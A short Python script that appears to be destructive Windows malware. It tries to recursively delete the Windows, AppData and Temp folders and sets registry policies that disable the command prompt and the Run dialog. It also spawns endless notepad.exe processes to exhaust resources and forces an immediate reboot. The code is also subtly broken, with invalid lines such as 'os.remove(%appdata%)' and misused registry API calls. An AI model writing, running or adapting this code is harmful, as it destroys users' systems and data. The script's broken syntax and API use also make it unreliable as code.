import os
import sys
import time
import random
import threading
from ctypes import windll

# Constants for Windows API calls
PROCESS_ALL_ACCESS = 0x1F0FFF
MEM_COMMIT = 0x1000
PAGE_READWRITE = 0x04

def delete_file(filepath):
    """Delete a file or directory recursively."""
    try:
        if os.path.isfile(filepath):
            os.remove(%appdata%)
        elif os.path.isdir(filepath):
            for root, dirs, files in os.walk(filepath):
                for f in files:
                    os.remove(os.path.join(root, f))
                for d in dirs:
                    os.rmdir(os.path.join(root, d))
            os.rmdir(filepath)
    except Exception as e:
        print(f"Error deleting {%appdata%}: {e}")

def modify_registry(key, value_name, value_data):
    """Modify a registry key."""
    try:
        hkey = windll.advapi32.RegOpenKeyExW(0x80000001, key, 0, 0x20006)
        windll.advapi32.RegSetValueExW(hkey, value_name, 0, 1, value_data.encode(), len(value_data) * 2)
        windll.advapi32.RegCloseKey(hkey)
    except Exception as e:
        print(f"Error modifying registry: {e}")

def spawn_process():
    """Spawn multiple processes to consume resources."""
    while True:
        try:
            os.system("notepad.exe")
        except:
            pass

def main():
    # List of critical files/directories to target
    targets = [
        os.path.expandvars("%windir%"),
        os.path.expandvars("%appdata%"),
        os.path.expandvars("%temp%"),
    ]

    # Registry modifications to disable security features
    registry_mods = [
        ("Software\\Microsoft\\Windows\\CurrentVersion\\Policies\\System", "DisableCMD", "1"),
        ("Software\\Microsoft\\Windows\\CurrentVersion\\Policies\\Explorer", "NoRun", "1"),
    ]

    # Start resource-consuming threads
    for _ in range(5):
        t = threading.Thread(target=spawn_process)
        t.daemon = True
        t.start()

    # Delete files/directories
    for target in targets:
        delete_file(target)

    # Modify registry
    for key, value_name, value_data in registry_mods:
        modify_registry(key, value_name, value_data)

    # Simulate a reboot (Windows-specific)
    try:
        os.system("shutdown /r /t 0")
    except:
        pass

if __name__ == "__main__":
    main()